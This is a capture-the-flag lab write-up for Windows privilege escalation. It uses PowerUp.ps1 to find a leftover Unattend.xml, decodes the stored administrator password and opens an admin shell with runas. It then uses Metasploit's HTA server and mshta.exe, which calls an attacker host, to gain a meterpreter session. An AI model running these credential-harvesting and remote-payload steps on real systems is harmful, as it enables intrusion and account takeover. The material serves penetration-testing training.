# Unattended Installation

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine and a Windows machine.

Your task is to run [PowerUp.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1) Powershell script to find a common Windows privilege escalation flaw that depends on misconfigurations. The [PowerSploit](https://github.com/PowerShellMafia/PowerSploit) post-exploitation framework has been provided to you on the Windows machine.

**Objective:** Gain access to meterpreter session with high privilege.

## Tools

The best tools for this lab are:

* PowerUp.ps1
* Metasploit Framework
* Powershell

## Writeup

```sh
cd .\Desktop\PowerSploit\Privesc\
```

<figure><img src="../../../../../.gitbook/assets/image (83).png" alt=""><figcaption></figcaption></figure>

```sh
powershell -ep bypass
. .\PowerUp.ps1
Invoke-PrivescAudit
```

<figure><img src="../../../../../.gitbook/assets/image (84).png" alt=""><figcaption></figcaption></figure>

```sh
cat C:\Windows\Panther\Unattend.xml
```

<figure><img src="../../../../../.gitbook/assets/image (85).png" alt=""><figcaption></figcaption></figure>

```powershell
$password='QWRtaW5AMTIz'
$password=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($password))
echo $password
```

<figure><img src="../../../../../.gitbook/assets/image (86).png" alt=""><figcaption></figcaption></figure>

```sh
runas.exe /user:administrator cmd
Admin@123
whoami
```

<figure><img src="../../../../../.gitbook/assets/image (87).png" alt=""><figcaption></figcaption></figure>

### Persistencia

```
msfconsole -q
use exploit/windows/misc/hta_server
exploit

mshta.exe http://10.10.31.2:8080/Bn75U0NL8ONS.hta

sessions -i 1
cd /
cd C:\\Users\\Administrator\\Desktop
dir
cat flag.txt
```
